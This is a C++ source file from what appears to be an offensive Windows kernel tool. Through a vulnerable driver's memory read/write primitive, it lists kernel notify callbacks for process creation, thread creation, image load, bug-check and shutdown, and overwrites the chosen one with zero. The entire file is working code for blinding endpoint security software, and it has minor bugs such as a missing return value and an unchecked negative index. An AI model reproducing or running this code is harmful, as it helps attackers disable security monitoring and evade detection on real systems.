#include "callbacks.h"


// Linked List Parser
void ParseLinkedListCallbacks(VulnerableDriver& driver, UINT64 listHead, const std::vector<DriverInfo>& driverlist) {

    UINT64 flink = 0;
    driver.Read(&flink, listHead, 8);
    int choice;
    UINT64 targetAddresses[64];
    int count = 0;
    const int maxWalk = 0x10000;
    int walked = 0;
    printf(" -- Walking that chain -- \n");

    while (flink != 0 && flink != listHead && walked++ < maxWalk && count < 64) {
        UINT64 callbackRoutine = 0;
        UINT64 pointerAddress = flink + 0x10;

       
        driver.Read(&callbackRoutine, pointerAddress, 8);
        bool found = false;
        for (int j = 0; j < driverlist.size(); j++) {
            if (callbackRoutine >= driverlist[j].address && callbackRoutine <= (driverlist[j].size + driverlist[j].address)) {
                printf("#%d: Callback of %llx in %s\n", count, callbackRoutine, driverlist[j].name);
                found = true;
                break;
            }
        }
		if (!found) {
			// sometimes its in device object. gotta check there. 
			UINT64 driverObject = 0;
			driver.Read(&driverObject, callbackRoutine + 0x08, 8); // check driver object

					
			//  DriverObject + 0x40 has the name too
			UINT64 nameBuffer = 0;
			driver.Read(&nameBuffer, driverObject + 0x40, 8);
			// Read the first 16 bytes (8 UTF-16 characters) of the name
			char16_t drvName[64] = { 0 };
			driver.Read((UINT64*)drvName, nameBuffer, 64);

			printf("#%d: Device Object at %llx belongs to: %ls\n", count, callbackRoutine, (wchar_t*)drvName);
			

            targetAddresses[count] = pointerAddress;
            count++;
        }

        // Advance to next node
        driver.Read(&flink, flink, 8);
    }
    printf("Select callback to delete. Pick a number >= %d to cancel.\n", count);
    scanf_s("%d", &choice);

    if (choice >= count || choice < 0) {
        printf("Canceled.\n");
        return;
    }

    printf("[*] Deleting pointer at %llx\n", targetAddresses[choice]);
    UINT64 quickprint = 0;
    driver.Read(&quickprint, targetAddresses[choice], 8);
    printf("Re-instate with:\n.\\ropkit.exe write %016llx %016llx\n", targetAddresses[choice], quickprint);

    UINT64 zero = 0;
    driver.Write(targetAddresses[choice], zero);
    printf("[+] Callback successfully zeroed out!\n");
}


//inits drievers duhh
std::vector<DriverInfo> initdriverinfo() {
	auto NtQuerySysInfo = (pNtQuerySystemInformation)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

	std::vector<DriverInfo> driverlist;
	ULONG size = 0;
	
	NtQuerySysInfo((SYSTEM_INFORMATION_CLASS)11, nullptr, 0, &size); //size grabbing

	std::vector<BYTE> buffer(size);
	PSYSTEM_MODULE_INFORMATION modules = reinterpret_cast<PSYSTEM_MODULE_INFORMATION>(buffer.data()); // idek


	NTSTATUS status = NtQuerySysInfo(SystemModuleInformation, modules, size, &size);


	if (status == 0) {
		ULONG i = 0;
		while (i < modules->ModulesCount) {
			DriverInfo driver = { 0 };
			driver.address = (UINT64)modules->Modules[i].ImageBaseAddress;
			driver.size = (UINT64)modules->Modules[i].ImageSize;

			//name finding
			const char* namedrv = (const char*)(modules->Modules[i].Name + modules->Modules[i].NameOffset);
			strcpy_s(driver.name, namedrv);
			//printf("drver address: %llx, size: %llx, name: %s\n", driver.address, driver.size, driver.name);  //teting line
			driverlist.push_back(driver);
			i++;
		}
	}
	
	return driverlist;
}

//enum drivers duhh -- nah nevermind now this also removoes them
void ParseNormalCallbacks(VulnerableDriver& driver, UINT64 callbacklist, const kerneloffsets& offsets, const std::vector<DriverInfo>& driverlist) {
	UINT64 printer;
	int amount = -1;
	int choice;
	UINT64 array[64];

	printf(" -- pick which address you would like to remove!-- \n");
	for (int i = 0; i < 64; i++) {
		driver.Read(&printer, callbacklist, 0x8);
		if (printer) { 
			//parsing the list
			UINT64 realaddr = printer & ~0xFULL; //clear bottom bit
			driver.Read(&printer, realaddr+0x8, 0x8); //move away from ref.
			//logic for finding out what driver we are inside of
			
			for (int j = 0; j < driverlist.size(); j++) {
				if (printer >= driverlist[j].address && printer <= (driverlist[j].size + driverlist[j].address)) {
					printf("#%d: Callback of %llx in %s\n", i, printer, driverlist[j].name);
				}
			}
		}
		array[i] = callbacklist;
		callbacklist += 0x8;
	}

	printf("Select callback to delete. Pick a number > 65 for other.  \n");
	scanf_s("%d", &choice);
	if (choice > 64) {
		printf("selected choice not here.\n");
		return;
	}
	printf("Deleting %llx\n", array[choice]);
	UINT64 quickprint;
	driver.Read(&quickprint, array[choice], 0x8);
	printf("Re-instate with:\n.\\ropkit.exe write %016llx %016llx\n", array[choice], quickprint);
	UINT64 zero = 0;
	driver.Write(array[choice], zero);
	printf("[+] Callback successfully zeroed out!\n");
}



UINT64 removecallback(VulnerableDriver& driver, const kerneloffsets& offsets) {
	std::vector<DriverInfo> driverlist = initdriverinfo();
	//find offset at ntoskrnl to find the list
	UINT64 notifylist;


	printf("This supports callback deletion for: \n [1] PspCreateProcessNotifyRoutine\n [2] PspCreateThreadNotifyRoutine \n [3] PspLoadImageNotifyRoutine \n [4] KeRegisterBugCheckCallback\n [5] IoRegisterShutdownNotification\n");
	int choice;
	scanf_s("%d", &choice);
	if (choice == 1) {
		printf("Listing all callbacks for PspCreateProcessNotifyRoutine: \n");
		notifylist = offsets.NTOSKRNLbase + offsets.PspCreateProcessNotifyRoutine;
		ParseNormalCallbacks(driver, notifylist, offsets, driverlist);
	}
	else if (choice == 2) {
		printf("Listing all callbacks for PspCreateThreadNotifyRoutine: \n");
		notifylist = offsets.NTOSKRNLbase + offsets.PspCreateThreadNotifyRoutine;
		ParseNormalCallbacks(driver, notifylist, offsets, driverlist);
	}
	else if (choice == 3) {
		printf("Listing all callbacks for PspLoadImageNotifyRoutine: \n");
		notifylist = offsets.NTOSKRNLbase + offsets.PspLoadImageNotifyRoutine;
		ParseNormalCallbacks(driver, notifylist, offsets, driverlist);
	}
	else if (choice == 4) {
		printf("Listing all callbacks for KeRegisterBugCheckCallback: \n");
		notifylist = offsets.NTOSKRNLbase + offsets.KeBugCheckCallbackListHead;
		ParseLinkedListCallbacks(driver, notifylist, driverlist); 
	}
	else if (choice == 5) {
		printf("Listing all callbacks for IopNotifyShutdownQueueHead: \n");
		notifylist = offsets.NTOSKRNLbase + offsets.IopNotifyShutdownQueueHead;
		ParseLinkedListCallbacks(driver, notifylist, driverlist); 
	}
	else {
		printf("choice not in here, giving up. \n");
	}
}